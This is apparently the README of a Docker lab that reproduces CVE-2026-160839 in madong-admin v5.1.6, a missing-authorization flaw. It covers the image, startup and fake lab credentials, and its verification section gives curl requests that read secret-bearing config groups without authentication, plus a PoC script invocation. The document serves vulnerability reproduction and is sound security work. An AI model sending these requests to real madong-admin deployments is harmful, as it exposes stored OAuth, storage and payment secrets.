# madong-admin 5.1.6 漏洞复现环境（CVE-2026-160839）

单容器复现环境：Debian bookworm-slim + PHP 8.2.37（Webman 2.2）+ MariaDB 10.11 + Redis 7，
运行官方 `madong-code/madong-admin` **v5.1.6** 源码（tag `v5.1.6`，commit `c5d91de65e45fe568d27c34c88978fa24dad60a0`）。

- 漏洞：`ConfigController::getByGroup()` 缺授权（CWE-862）——未认证 `GET /adminapi/system/config/group/{group_code}`
  可读取任意 `sys_config` 分组，包含第三方登录 `app_secret`、对象存储凭据、支付设置等。
- 每条漏洞的证据与结论见 `REPORT-CVE-2026-160839.md`；交付契约见 `MANIFEST.json`。

## 镜像与 tar

- 镜像名：`madong-admin:5.1.6`（`docker load` 后 `docker images` 可见；digest 见 `MANIFEST.json` 的 `image.digest`）
- tar 交付位置：外部目录 `/home/wsl/chat/docker_tar/` 下的 `madong-admin_5.1.6_w029.tar`
  （**不在本交付目录内**；sha256/字节数见 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes`）
- 导入与校验：

```bash
sha256sum /path/to/madong-admin_5.1.6_w029.tar    # 对照 MANIFEST.json 的 tar_sha256
docker load -i /path/to/madong-admin_5.1.6_w029.tar
docker images | grep madong-admin                 # 标签 madong-admin:5.1.6
```

- 瘦身审计（见 `MANIFEST.json` 的 `image.slimming`）：`profile=repro-rebuild`，
  `before_bytes=1282124269` → `after_bytes=591155695`；
  方法：`multi-stage-build(reuse-app-stage)`、`debian-bookworm-slim-base`、
  `drop-apache-and-php-src-build-deps`、`apt-no-install-recommends`、
  `drop-preinit-mysql-datadir`、`drop-docs-man-locale-apt-cache`。

## 启动

```bash
docker run -itdP --name madong-lab madong-admin:5.1.6
docker port madong-lab 8500        # 例：0.0.0.0:32384，-P 每次重新分配端口，必须现查
```

- 容器内端口 **8500**（Webman HTTP）。`-P` 每次重新分配宿主端口，`docker port <容器名> 8500` 现查。
- 访问本机映射端口请加 `--noproxy '*'`（避免宿主机全局 HTTP 代理劫持）：

```bash
P=$(docker port madong-lab 8500 | head -1 | sed 's/.*://')
curl -s --noproxy '*' "http://127.0.0.1:$P/adminapi/system/config/group/default" | head -c 400
```

- 首次启动 entrypoint 自动：初始化并启动 MariaDB/Redis → `php webman install:madong`（官方 CLI 安装，
  建表 + 种子 + 管理员 + `.env` + `install.lock`）→ 写入实验假凭据（`/opt/lab/lab_preseed.php`）→ 启动 Webman。
  日志出现 `Start success` 表示就绪（一般 15~30 秒）。之后再次启动会跳过安装（`install.lock` 存在）。
- 容器停止时 entrypoint 会按序停 Webman → MariaDB → Redis（`docker stop` 即可）。

## 默认凭据（实验室值，严禁用于真实环境）

- 数据库：MariaDB `127.0.0.1:3306`，库 `madong`，用户 `madong`，口令 `lab_db_pass_only`（仅容器内监听）
- 后台管理员：`admin` / `LabAdmin@123456`（仅用于本实验；前端管理界面未随镜像提供）
- `sys_config` 中的第三方登录/支付/对象存储凭据全部是**实验预置的明显假值**（`LAB_FAKE_*`），
  由构建材料 `docker/lab/lab_preseed.php` 写入，不是真实密钥：
  - `default` 分组：`web_third_party_config`（wechat/github app_secret）、`oss`、`cos`、`qiniu`、`s3`
  - 自定义分组：`oss_storage`、`payment`（用于演示任意 `group_code` 可读）
- 可用环境变量覆盖（entrypoint 未参数化时可直接改镜像内 `/var/www/html/.env`）：
  `DB_HOST/DB_PORT/DB_DATABASE/DB_USERNAME/DB_PASSWORD/DB_PREFIX`、`REDIS_HOST/REDIS_PORT` 等。

## 一键验证

```bash
P=$(docker port madong-lab 8500 | head -1 | sed 's/.*://')

# 对照：需要登录的接口 → 401
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$P/adminapi/system/config/all-grouped"   # 401

# 漏洞触发：未认证读取任意配置分组 → 200
curl -s --noproxy '*' "http://127.0.0.1:$P/adminapi/system/config/group/default" | head -c 400              # 含 LAB_FAKE_* 假凭据
curl -s --noproxy '*' "http://127.0.0.1:$P/adminapi/system/config/group/oss_storage"                        # 自定义分组
curl -s --noproxy '*' "http://127.0.0.1:$P/adminapi/system/config/group/payment"                            # 支付分组
```

或用交付目录内的 PoC 一键验证（不抓包时）：

```bash
python3 poc/cve-2026-160839.py --target "http://127.0.0.1:$P"
# 末行预期：REPRO_VERDICT: PASS ...
```

## 已知现象（不是镜像坏了）

- 未下载/构建前端（admin/web/install 前端仓库），因此 `/`、`/admin`、`/install` 返回 302/404 或提示未找到页面；
  本镜像只提供后端 API。`/install` 路由放行的页面不存在属于预期（已由 CLI 安装完成，`install.lock` 已创建）。
- 首次启动需 15~30 秒完成数据库初始化与官方安装；期间 8500 端口尚未监听。
- 使用 MariaDB 10.11 而不是 MySQL 8（应用层兼容，仅数据存储差异）；应用与 DB/Redis 同容器。
- `php webman install:madong` 输出会打印「前端构建跳过」，属正常。
- 镜像内 `docker/lab/*` 构建材料不在交付目录内（已归档到兄弟 `madong-admin_5.1.6_build/`）；
  API 行为完全来自官方 v5.1.6 源码，未改动业务代码。

## 安全声明

- 本镜像为**漏洞复现专用实验室环境**，默认口令弱、存在未认证配置读取漏洞，
  **严禁暴露到公网或任何不可信网络**，仅限本机/隔离内网使用。
- 镜像内所有凭据均为明显假值（`LAB_FAKE_*`、`lab_db_pass_only`、`LabAdmin@123456`），未使用任何真实密钥。
- 使用完毕请 `docker rm -f madong-lab` 清理容器（不挂卷时数据随容器删除）。

## 这个环境不覆盖什么（边界）

- 仅验证 madong-admin **v5.1.6**（受影响版本）；未验证其它版本/补丁版本或 SaaS 版。
- 未通过真实登录 + 写接口创建配置（`POST /adminapi/system/config` 需管理员权限）；实验凭据由安装后的
  SQL 预置等价写入 `sys_config`（见 `docker/lab/lab_preseed.php`，已归档到 `_build`）。
- 未验证对象存储/支付/第三方登录的真实外呼（凭据为假值）。
- 未覆盖 `getByCode` 等其它 `AllowAnonymous` 接口；未做其它攻击面排查。
- 详细证据、对照与边界见 `REPORT-CVE-2026-160839.md`。

## 交付物索引

- `MANIFEST.json` —— 交付契约（镜像 digest、tar sha256/bytes、瘦身审计、每条 CVE 的 verdict/nonce/pcap）
- `REPORT-CVE-2026-160839.md` —— 漏洞复现报告
- `poc/cve-2026-160839.py` —— PoC（末行 `REPRO_VERDICT`）
- `evidence/CVE-2026-160839.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv` —— 抓包证据与校验

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160839 | PASS | 144 | evidence/CVE-2026-160839.pcap | poc/cve-2026-160839.py | REPORT-CVE-2026-160839.md | 未认证 GET /adminapi/system/config/group/{default,oss_storage,payment} 均 HTTP 200 并披露 9 项实验预置假凭据（OAuth app_secret/OSS/COS/七牛/S3/自定义组/支付）；对照 all-grouped 401、POST store 401、不存在分组为空 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
